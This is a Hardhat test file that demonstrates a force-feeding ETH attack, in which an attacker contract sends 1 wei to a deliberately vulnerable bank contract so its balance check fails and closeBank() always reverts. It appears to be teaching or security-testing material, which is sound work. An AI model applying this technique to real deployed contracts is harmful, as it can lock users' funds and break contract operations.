
const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("Force-feeding ETH attack on VulnerableBank", function () {
  it("breaks closeBank by sending ETH without deposit()", async function () {
    const [owner, alice, attacker] = await ethers.getSigners();

    const Bank = await ethers.getContractFactory("VulnerableBank");
    const bank = await Bank.deploy();
    await bank.waitForDeployment();

    // Alice deposits 5 ETH
    await bank.connect(alice).deposit({
      value: ethers.parseEther("5")
    });

    console.log("Bank balance before attack:",
      ethers.formatEther(await ethers.provider.getBalance(await bank.getAddress())));

    console.log("Recorded deposits before attack:",
      ethers.formatEther(await bank.totalDeposits()));

    // Deploy attacker contract with 1 wei
    const Attacker = await ethers.getContractFactory("ForceFeedAttacker");
    const attackerContract = await Attacker.connect(attacker).deploy({
      value: 1n
    });
    await attackerContract.waitForDeployment();

    // Force-send 1 wei to the bank
    await attackerContract.attack(await bank.getAddress());

    const realBalance = await ethers.provider.getBalance(await bank.getAddress());
    const recordedDeposits = await bank.totalDeposits();

    console.log("Bank balance after attack:", realBalance.toString());
    console.log("Recorded deposits after attack:", recordedDeposits.toString());

    expect(realBalance).to.equal(recordedDeposits + 1n);

    // Closing the bank should now fail
    await expect(
      bank.connect(owner).closeBank()
    ).to.be.reverted;

    console.log("closeBank() reverted successfully!");
  });
});
